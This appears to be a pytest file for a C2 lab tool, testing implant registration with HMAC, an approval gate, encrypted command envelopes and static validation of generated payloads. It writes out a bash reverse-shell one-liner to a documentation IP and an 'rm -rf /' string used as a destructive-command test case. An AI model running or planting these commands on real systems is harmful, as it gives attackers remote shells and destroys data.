"""C22 原生 C2 加密信道回归：密钥落库加密、HMAC 注册、审批、AES-GCM 信封、Payload 自检。"""
from __future__ import annotations

import sqlite3

from app.tools import c2_lab, c2_protocol


def test_implant_register_verify_approve_and_envelope(monkeypatch, tmp_path):
    from app.db import session as session_mod

    monkeypatch.setattr(session_mod, "DB_PATH", str(tmp_path / "c2p.db"))
    monkeypatch.setenv("RIDDLE_VAULT_KEY", "unit-test-c2-protocol-key")

    created = c2_protocol.create_implant(task_id="t_c2p", note="demo", db_path=str(tmp_path / "c2p.db"))
    assert created["ok"] is True
    iid = created["implant_id"]
    secret = created["secret"]

    # 密文落库，不含明文密钥
    conn = sqlite3.connect(str(tmp_path / "c2p.db"))
    try:
        enc = conn.execute("SELECT secret_enc FROM c2_implants WHERE id = ?", (iid,)).fetchone()[0]
    finally:
        conn.close()
    assert enc.startswith("v2:") and secret not in enc
    listed = c2_protocol.list_implants(task_id="t_c2p", db_path=str(tmp_path / "c2p.db"))
    assert len(listed) == 1 and listed[0]["secret_set"] is True and "secret" not in listed[0]

    # 错误签名被拒
    bad = c2_protocol.verify_registration(iid, "n1", "0" * 64, db_path=str(tmp_path / "c2p.db"))
    assert bad["ok"] is False and "HMAC" in bad["error"]

    # 正确 HMAC 注册 → pending_approval；未审批前信封打不开
    sig = c2_protocol.sign_registration(secret, iid, "n1")
    ok = c2_protocol.verify_registration(iid, "n1", sig, db_path=str(tmp_path / "c2p.db"))
    assert ok["ok"] is True and ok["status"] == "pending_approval"
    env_in = c2_protocol.seal_envelope(secret, {"cmd": "id"})
    blocked = c2_protocol.open_frame(iid, env_in, db_path=str(tmp_path / "c2p.db"))
    assert blocked["ok"] is False and blocked.get("approval_required") is True

    # 审批后：服务端下发/接收信封均可解密，篡改密文失败
    assert c2_protocol.approve_implant(iid, True, db_path=str(tmp_path / "c2p.db"))["status"] == "approved"
    opened = c2_protocol.open_frame(iid, env_in, db_path=str(tmp_path / "c2p.db"))
    assert opened["ok"] is True and opened["payload"] == {"cmd": "id"}

    sealed = c2_protocol.seal_frame(iid, {"type": "task", "cmd": "whoami"}, db_path=str(tmp_path / "c2p.db"))
    assert sealed["ok"] is True
    tampered = dict(sealed["envelope"])
    ct = tampered["ciphertext"]
    tampered["ciphertext"] = ct[:-2] + ("AA" if ct[-2:] != "AA" else "BB")
    bad_open = c2_protocol.open_frame(iid, tampered, db_path=str(tmp_path / "c2p.db"))
    assert bad_open["ok"] is False and "解密" in bad_open["error"]


def test_payload_static_validation_and_c2_lab_integration():
    good = c2_protocol.validate_payload_static("bash", "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1", "203.0.113.7", 4444)
    assert good["ok"] is True

    bad = c2_protocol.validate_payload_static("bash", "rm -rf / ; bash -c x 203.0.113.7 4444", "203.0.113.7", 4444)
    assert bad["ok"] is False and any("破坏性" in w for w in bad["warnings"])

    missing_host = c2_protocol.validate_payload_static("bash", "bash -i >& /dev/tcp/x/1 0>&1", "203.0.113.9", 4444)
    assert missing_host["ok"] is False

    r = c2_lab.generate_payload("bash", "203.0.113.7", 4444)
    assert r["ok"] is True and r.get("static_check", {}).get("ok") is True
